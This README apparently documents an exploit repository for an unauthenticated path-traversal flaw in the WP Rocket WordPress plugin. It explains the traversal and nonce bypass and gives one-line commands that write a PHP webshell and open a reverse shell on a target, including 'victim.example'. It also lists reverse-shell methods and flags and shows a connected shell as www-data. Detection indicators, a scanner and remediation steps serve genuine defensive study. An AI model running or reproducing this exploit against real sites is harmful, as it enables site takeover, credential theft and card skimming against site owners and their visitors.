<div align="center">

# CVE-2026-125812 — WP Rocket RCE

**Unauthenticated path traversal → remote code execution in WP Rocket &lt; 3.24.2**
Lab · exploit · reverse shell · remote scanner

![CVSS](https://img.shields.io/badge/CVSS%203.1-9.8%20CRITICAL-critical?style=flat-square)
![CWE](https://img.shields.io/badge/CWE--22-Path%20Traversal-orange?style=flat-square)
![Auth](https://img.shields.io/badge/auth-required%3A%20none-red?style=flat-square)
![Python](https://img.shields.io/badge/python-3.8%2B-blue?style=flat-square)
![Docker](https://img.shields.io/badge/lab-docker%20compose-2496ED?style=flat-square)
![Author](https://img.shields.io/badge/author-luscious8-9cf?style=flat-square)

`author: luscious8`

</div>

> [!WARNING]
> **Authorised testing only.** This repository contains a working exploit and drops an
> unauthenticated PHP webshell. Run it only against systems you own or have written
> permission to test — your own lab, a bug-bounty target inside its scope, or a contracted
> engagement. Unauthorised use is a criminal offence in most jurisdictions. The author
> accepts no liability for misuse.

---

## At a glance

| | |
|---|---|
| **CVE** | CVE-2026-125812 |
| **Weakness** | CWE-22 — Improper Limitation of a Pathname to a Restricted Directory |
| **CVSS 3.1** | **9.8 Critical** — `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| **Product** | WP Rocket (WP Media), premium WordPress caching/performance plugin |
| **Affected** | all versions **< 3.24.2** |
| **Fixed** | **3.24.2** (2026-11-19) · latest 3.24.3 (2026-11-26) |
| **Auth required** | **none** — unauthenticated, no user interaction |
| **Precondition** | "Host Fonts Locally" **or** "LazyLoad for CSS background images" enabled |
| **Impact** | remote code execution on the web server |
| **Scale** | plugin used on 5.5M+ sites / 386k+ customers |
| **Status** | **actively exploited in the wild** since 2026-11-25 |
| **Found by** | Vorelito, via the Patchstack Bug Bounty Program |

---

## Contents

- [Quick start](#quick-start)
- [Why this works](#why-this-works)
- [Impact — what an attacker actually gets](#impact--what-an-attacker-actually-gets)
- [Who is exposed](#who-is-exposed)
- [The lab](#the-lab)
- [Exploit usage](#exploit-usage)
- [Scanner usage](#scanner-usage)
- [Detection & response](#detection--response)
- [Remediation](#remediation)
- [Validation results](#validation-results)
- [Limitations](#limitations)
- [References](#references)

---

## Quick start

```bash
git clone <this-repo> && cd wprocketshell

./lab.sh up                                  # 1. bring the lab up (~60s)
python3 ghost_rce.py http://127.0.0.1:8181   # 2. shell
```

That is the whole workflow. The tool auto-detects the callback address the target can reach,
recovers the beacon nonce, writes the PHP shell through the traversal, upgrades to a PTY and
catches a reverse shell on a free port. No flags needed.

Against a real target it is the same shape:

```bash
python3 ghost_rce.py https://victim.example
```

If the target is **not** vulnerable it says so, professionally, and exits non-zero:

```
  +---------------------------------------------------------------+
  | ASSESSMENT - CVE-2026-125812                                  |
  +---------------------------------------------------------------+
  | target      : https://victim.example                          |
  | assessment  : NOT VULNERABLE                                  |
  | wp rocket   : detected (version 3.24.2)                       |
  | reason      : traversal refused - WP Rocket 3.24.2 is patched |
  | result      : no shell opened, nothing was written             |
  +---------------------------------------------------------------+
```

Requirements: Python 3.8+ (stdlib only — no `pip install`), Docker + Compose for the lab,
`openssl` on PATH (the listener's self-signed certificate is generated automatically).

---

## Why this works

### The vulnerable data flow

WP Rocket injects a small script into every page that measures the rendered page and reports
what it loaded back to the site, so the plugin can build optimised assets:

```
 visitor / attacker                    WordPress                          attacker server
        |                                   |                                     |
        |-- GET / ------------------------> |                                     |
        |<-- page + rocket_beacon_data ---- |   (nonce, ajax_url, is_mobile)      |
        |                                   |                                     |
        |-- POST admin-ajax.php ----------> |                                     |
        |   action=rocket_beacon            |   wp_ajax_nopriv_rocket_beacon      |
        |   rocket_beacon_nonce=<guest>     |   -> no capability check            |
        |   results={preload_fonts:[URL]}   |   -> URL stored for next pass       |
        |<-- {"success":true} ------------- |                                     |
        |                                   |                                     |
        |-- GET / (rebuild) --------------> |   optimisation pass runs            |
        |                                   |-- GET <attacker CSS> -------------> |
        |                                   |<-- @font-face{src:url(...)} ------ |
        |                                   |-- GET <attacker font> ------------> |
        |                                   |<-- <?php ... ?> ------------------ |
        |                                   |   WRITES IT TO DISK                 |
        |                                   |   using the RAW remote path         |
        |-- GET /wp-content/wp-rocket-      |                                     |
        |      config/shell.php ----------> |                                     |
        |<-- executed PHP output ---------- |                                     |
```

Two decisions make this exploitable:

1. **The beacon endpoint is unauthenticated** and accepts a `preload_fonts` list of arbitrary
   URLs — no capability check, and no validation strong enough on the reported URL.
2. **The reported URL is later used as a filesystem path** when the font is "hosted locally",
   and that path is never normalised or confined to the fonts directory.

### The traversal math

The local save path is built by appending the **raw, unnormalised URL path** onto the fonts
cache directory. WP Rocket's real cache layout is:

```
wp-content/cache/wp-rocket/<host>/<blog_id>/fonts/
```

Five `../` segments from `fonts/` land exactly in `wp-content/`:

```
wp-content/cache/wp-rocket/127.0.0.1:8181/1/fonts/../../../../../wp-rocket-config/shell.php
                                       └─ fonts ─┘└──┬──┘
                                                      └── 5 x ../ = wp-content/
```

So an `@font-face` source of

```
https://attacker/../../../../../wp-rocket-config/shell.php
```

makes the target download attacker-controlled bytes and **write them to
`wp-content/wp-rocket-config/shell.php`** — inside the webroot. Note the asymmetry that makes
this work: the HTTP client normalises `..` when *fetching* (so our server receives a plain
`/wp-rocket-config/shell.php`), but the **filesystem path keeps the `..`** and resolves out of
the fonts directory.

### Why unauthenticated

The beacon handler is registered as `wp_ajax_nopriv_rocket_beacon`, because it must serve
anonymous visitors — every page view reports measurements. The only gate is a **nonce**, which
is a CSRF token, not an authorisation control: it is printed into the HTML for every visitor,
and this tool simply reads it out of the page (`rocket_beacon_data.nonce`).

### Why a file write becomes RCE

The write is not limited to font binaries — the body is whatever the attacker's server returns.
Writing a `.php` file anywhere under the webroot means the next request to that URL is executed
by PHP, with the privileges of the web-server user (`www-data` on Debian/Ubuntu images,
`apache`/`nginx` elsewhere).

One wrinkle that trips up naive exploitation: the write happens during an **optimised-asset
rebuild**, not inline in the beacon request. If the page is served from cache, that pass never
runs and nothing is written. This tool handles that with a cache-buster and retries — see
[Troubleshooting](#troubleshooting).

---

## Impact — what an attacker actually gets

This is not a proof-of-concept curiosity. Successful exploitation is **unauthenticated remote
code execution on the web server**, and the consequences chain outward from there.

**Immediate**

- Arbitrary command execution as the web-server user — read, write or delete any file the site
  can touch, including `wp-config.php`.
- `wp-config.php` holds the **database credentials**: site content, the user table, password
  hashes, and any customer data the site stores (orders, addresses, support tickets) becomes
  readable directly from the database.
- Full site takeover: create administrator accounts, install plugins/themes, modify posts and
  pages, alter payment or checkout configuration.

**Persistent and quiet**

- Webshells and backdoors that survive plugin updates and even a WordPress core reinstall —
  patching closes the *entry* vector, it does **not** remove files already dropped.
- Scheduled tasks, malicious `mu-plugins`, a modified `wp-config.php`, or a fake admin user as
  re-entry paths.
- Defacement, SEO spam, hidden redirects and injected ads — often invisible to logged-out
  visitors while poisoning search results.

**Downstream / high severity**

- **Skimming on e-commerce.** Magecart-style JavaScript injected into the site steals card data
  from checkout pages; the victim organisation inherits the PCI-DSS consequences.
- **Compromise of visitors' browsers** through injected scripts — the attacker inherits the
  site's reputation and its traffic.
- **Lateral movement** on shared hosting: file and database access frequently reach
  neighbouring sites on the same account or server.
- **Data-protection exposure** — GDPR/CCPA notification duties once personal data is accessed.
- Reputational and financial damage from search-engine blacklisting and loss of trust.

**At internet scale**

- The plugin runs on **5.5M+ sites**, and both vulnerable features are common on
  performance-tuned sites.
- Exploitation turned **automated within a day** of the first observed attempt: tens of
  thousands of attempts were blocked on 2026-11-26 alone. Mass scanning and commodity botnets
  do not discriminate — an unpatched site is found, not targeted.

---

## Who is exposed

The attack path opens only when at least one of these **performance features is enabled**:

- **Host Fonts Locally** (self-host Google Fonts), and/or
- **LazyLoad for CSS background images**

Both are **off by default**, but both are routinely enabled by anyone following WP Rocket's own
performance recommendations — precisely the audience that installs this plugin. A site with
both disabled is not reachable through this path (other vectors in the same component were not
assessed).

Version matters independently: every release **before 3.24.2** contains the vulnerable code.

---

## The lab

`docker-compose.yml` starts WordPress + MariaDB on **http://127.0.0.1:8181**.

```bash
./lab.sh up          # start + install WordPress (non-interactive)
./lab.sh status      # stack, current variant, whether a shell is on disk
./lab.sh vuln        # emulate vulnerable WP Rocket 3.24.1  (default)
./lab.sh patched     # emulate patched   WP Rocket 3.24.2
./lab.sh logs        # the plugin's optimisation log (every write attempt)
./lab.sh shell       # bash inside the container
./lab.sh down        # stop, keep data
./lab.sh reset       # wipe volumes and rebuild
```

### Why the lab is an emulation (read this)

**WP Rocket is a paid plugin and is not distributed on wordpress.org** — `wp-rocket.zip`
returns HTTP 404, so genuine vulnerable 3.24.1 code cannot be downloaded or redistributed. The
lab therefore contains a **purpose-built emulation** of the documented vulnerable code path
(`lab/mu-plugins/000-wp-rocket-vuln-sim.php`), not the vendor binary. It reproduces:

- the `rocket_beacon_data` payload and its unauthenticated nonce;
- the `wp_ajax_nopriv_rocket_beacon` handler and its `preload_fonts` queue;
- the real cache depth `wp-content/cache/wp-rocket/<host>/1/fonts/`, so the five-level
  traversal lands where it does on a real install;
- the deferred optimisation pass that performs the download and the write.

The `patched` variant models the 3.24.2 fix: normalise the path, refuse anything that leaves
the fonts directory.

**Fidelity evidence:** the independent public PoC (`research/poc/poc.py`, by another author)
succeeds against this lab **unmodified**:

```
[listener] GET /font?x=//fonts.googleapis.com/css?family=x.woff2
[listener] GET /wp-rocket-config/shell.php
[+] Obtained guest rocket_beacon nonce
[+] RCE confirmed: http://127.0.0.1:8181/wp-content/wp-rocket-config/shell.php
```

That is strong evidence the emulated path matches the real one — but it is **not proof** that
any specific third-party site is exploitable. Confirm against a real WP Rocket install before
writing a finding.

---

## Exploit usage

### Reverse shell (default)

```bash
python3 ghost_rce.py http://127.0.0.1:8181
```

```
[+] callback listener on 0.0.0.0:9443  (https)
    target reachable at: https://host.docker.internal:9443, https://127.0.0.1:9443  (auto-detecting)
[+] nonce recovered: 9485dcf52b
[+] target reached us at https://host.docker.internal:9443
[+] MARKER PRESENT - the traversal wrote an executable PHP file
[+] using 'bash' (found: bash)
[+] reverse shell connected from 172.21.0.3:37306
[+] pty acquired via script(1) - job control, tab-completion and editing available
```

`Ctrl-C` detaches; the shell keeps running on the target.

### Command execution

```bash
python3 ghost_rce.py http://127.0.0.1:8181 --cmd 'id' --cmd 'ls -la' --cleanup
```

### Non-destructive verification

```bash
python3 ghost_rce.py http://127.0.0.1:8181 --verify --cleanup
```

### Flags

| Flag | Meaning |
|---|---|
| `--cmd CMD` | run a command through the webshell (repeatable); implies no reverse shell |
| `--verify` | prove code execution, then stop |
| `--cleanup` | make the webshell delete itself afterwards |
| `--listen HOST:PORT` | callback bind address (default `0.0.0.0:9443`, auto-alternates if busy) |
| `--public-url URL` | force the address the **target** uses to reach you |
| `--revshell PORT` | catch a reverse shell on this port (default: a free one) |
| `--revshell-host HOST` | override the connect-back address |
| `--revshell-method` | `auto` \| `bash` \| `python` \| `nc` (default `auto`, probes the target) |
| `--revshell-timeout S` | seconds to wait for the connection (default 60) |
| `--revshell-probe` | non-interactive: run a probe over the shell and exit |
| `--no-tty-upgrade` | skip the PTY upgrade (keeps the raw no-job-control shell) |
| `--retries N` | page-trigger attempts while waiting for the write (default 5) |
| `--no-tls` | serve the callback over plain HTTP |
| `--cert` / `--key` | TLS material for the listener (auto self-signed otherwise) |
| `--no-anim` / `--no-banner` | quiet output (also honours `NO_ANIM=1`) |
| `--verbose` | log every callback request |

### Exit codes

| Code | Meaning |
|---|---|
| `0` | exploited successfully (shell opened, or `--verify` passed) |
| `1` | target unreachable, HTTP error, or listener could not bind |
| `2` | **NOT VULNERABLE** (no beacon, patched version, or traversal refused) |
| `3` | beacon endpoint rejected the report / optimiser never reached us |
| `4` | inconclusive — vulnerability not demonstrated, target not proven safe |
| `5` | cannot bind the reverse-shell port |
| `6` | no reverse-shell connection arrived |
| `7` | no usable interpreter on the target (`bash`/`python3`/`nc`) |

---

## Scanner usage

`scan/wprocket_scan.py` triages hosts **without** exploiting them. **Passive by default**
(HTTP GETs only, nothing written). `--active` additionally recovers the beacon nonce and
submits an *empty* report to confirm the endpoint answers — still nothing written.

```bash
python3 scan/wprocket_scan.py https://example.com
python3 scan/wprocket_scan.py -f targets.txt --threads 20 --json out.json
python3 scan/wprocket_scan.py https://example.com --active
```

Verdicts: `VULNERABLE`, `LIKELY_VULNERABLE`, `ROCKET_VERSION_UNKNOWN`, `PATCHED`,
`NO_WP_ROCKET`, `UNREACHABLE`. Exit code `1` when anything is vulnerable, so it drops into CI
or a shell loop.

```
[VULNERABLE]  http://127.0.0.1:8181
    wp-rocket        yes  (rocket_beacon_data JS beacon, plugin asset path)
    version          3.24.1  via asset ?ver=
    fixed in         3.24.2
    host fonts       on  (local font file in cache)
    beacon nonce     9485dcf52b
    beacon probe     accepted
    confidence       high
```

---

## Detection & response

**Hunt for**

- `rocket_beacon` requests from clients that never loaded the page they report on;
- outbound HTTP(S) **from the web server** to unfamiliar hosts, `nip.io` domains,
  `trycloudflare.com` tunnels, or other possibly-compromised WordPress sites;
- unexpected PHP files in `wp-content/wp-rocket-config/`, `wp-content/uploads/`, or directly
  under `wp-content/` — the advisory's IoC pattern is `wp-media-*.php`, but any unexpected
  `.php` in those directories is suspicious;
- new administrator users, modified `wp-config.php`, unknown `mu-plugins`.

**Reported exploitation source IPs**

```
103.235.74.71    103.235.74.72    157.245.122.230  152.89.170.194
180.232.236.101  201.79.120.217   112.78.154.32    167.71.75.155
43.163.8.253     51.79.199.209
```

**Timeline**

| When (UTC) | Event |
|---|---|
| 2026-11-04 | reported to Patchstack |
| 2026-11-19 | 3.24.2 released |
| 2026-11-25 15:27 | first exploitation attempt observed |
| 2026-11-26 | tens of thousands of attempts blocked |
| 2026-11-26 | 3.24.3 released |

---

## Remediation

1. **Update to WP Rocket ≥ 3.24.2** (3.24.3 is current). This closes the entry vector.
2. **If you cannot patch immediately**, disable both **Host Fonts Locally** and
   **LazyLoad for CSS background images**.
3. **Patching is not cleanup.** Sweep for and remove files written before the update, review
   admin users and `wp-config.php`, and rotate database credentials and WordPress salts —
   assume anything readable by the web-server user was read.
4. Search server egress logs for the outbound callbacks described above.
5. Rotate any credentials stored on the host.

---

## Validation results

A/B against the same lab, both states verified end to end:

| Check | Vulnerable (3.24.1) | Patched (3.24.2) |
|---|---|---|
| `ghost_rce.py` verdict | **VULNERABLE** | **NOT VULNERABLE** |
| Exploit result | shell as `www-data` | traversal refused, nothing written |
| Exit code | `0` | `2` |
| Scanner | `VULNERABLE` (high) | `PATCHED` (high) |
| Optimiser log | `wrote 6053 bytes -> .../wp-rocket-config/shell.php` | `refused traversal: ...` |
| Upstream public PoC | `RCE confirmed` | n/a |

### Troubleshooting

**`marker not found` / the shell URL 404s.** The write happens on an optimised-asset rebuild,
and a cached page never triggers one. The tool cache-busts and retries (`--retries`, default
5), then reports the callback stage reached: `0/2` optimiser never ran · `1/2` stylesheet
fetched, font not downloaded · `2/2` font downloaded but the write was refused.

**`Address already in use`.** Another run holds the port; the default port auto-alternates
once, then fails with instructions. Check with `ss -ltnp | grep 9443`.

**`bash: no job control in this shell`.** The reverse shell is a socket, not a TTY, so bash
disables job control: Ctrl-C/Ctrl-Z are transmitted as data, `jobs`/`fg`/`bg` and line editing
are unavailable, and tools like `vi`/`less`/`top` misbehave. Commands still run normally. The
tool upgrades to a PTY automatically (`script -qc /bin/bash /dev/null`, falling back to
`python3 pty.spawn` or `socat`); disable with `--no-tty-upgrade`.

**Reverse shell never connects.** Outbound TCP from the web server is blocked, or your address
isn't routable from the target. Use `--public-url` / `--revshell-host` explicitly.

---

## Limitations

- The lab is an **emulation** of the vulnerable code path, not the vendor binary — see
  [why](#why-the-lab-is-an-emulation-read-this).
- Only the **Host Fonts Locally** path is exercised; the CSS-background-lazyload path from the
  same advisory is not reproduced.
- The emulated `patched` variant models the 3.24.2 behaviour (normalise + confine), not the
  literal vendor diff.
- TLS verification is relaxed **inside the lab emulation only**, so the target can fetch from a
  self-signed callback; real WP Rocket behaviour is unchanged.
- Exploitation assumes the five-level cache layout; heavily customised installs may differ.
- `--revshell-method python` / `nc` need those binaries on the target — the lab image ships
  **only bash**, which is why the default is `auto`.

---

## References

- [Patchstack advisory](https://patchstack.com/database/wordpress/plugin/wp-rocket/vulnerability/wordpress-wp-rocket-plugin-3-24-2-remote-code-execution-rce-vulnerability)
- [CVE record (MITRE)](https://www.cve.org/CVERecord?id=CVE-2026-125812) ·
  [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-125812)
- [The Hacker News — attackers exploit critical WP Rocket flaw](https://thehackernews.com/2026/12/hackers-target-critical-wp-rocket-flaw.html)
- [SOCRadar — CVE-2026-125812 exploited](https://socradar.io/blog/wp-rocket-vulnerability-cve-2026-125812/)
- [ThaiCERT advisory](https://www.thaicert.or.th/en/2026/12/02/wp-rocket-vulnerability-exploited-in-attacks-putting-wordpress-websites-at-risk-of-takeover/)
- Upstream public PoC: `dinosn/cve-2026-125812-poc` (used here only as a fidelity cross-check)

---

## Layout

```
.
├── ghost_rce.py                         # one-line launcher: python3 ghost_rce.py <target>
├── exploit/wprocket_ghost_rce.py        # exploit + luscious8 ghost shell
├── scan/wprocket_scan.py                # remote vulnerability scanner
├── docker-compose.yml                   # WordPress + MariaDB lab (port 8181)
├── lab.sh                               # lab control
├── lab/mu-plugins/000-wp-rocket-vuln-sim.php   # emulated vulnerable/patched plugin
├── lab/install.php                      # non-interactive WordPress installer
└── research/poc/                        # upstream PoC (fidelity cross-check)
```

---

<div align="center">

**`luscious8`** · the ghost writes where it should not

*Authorised testing only — know your scope.*

</div>
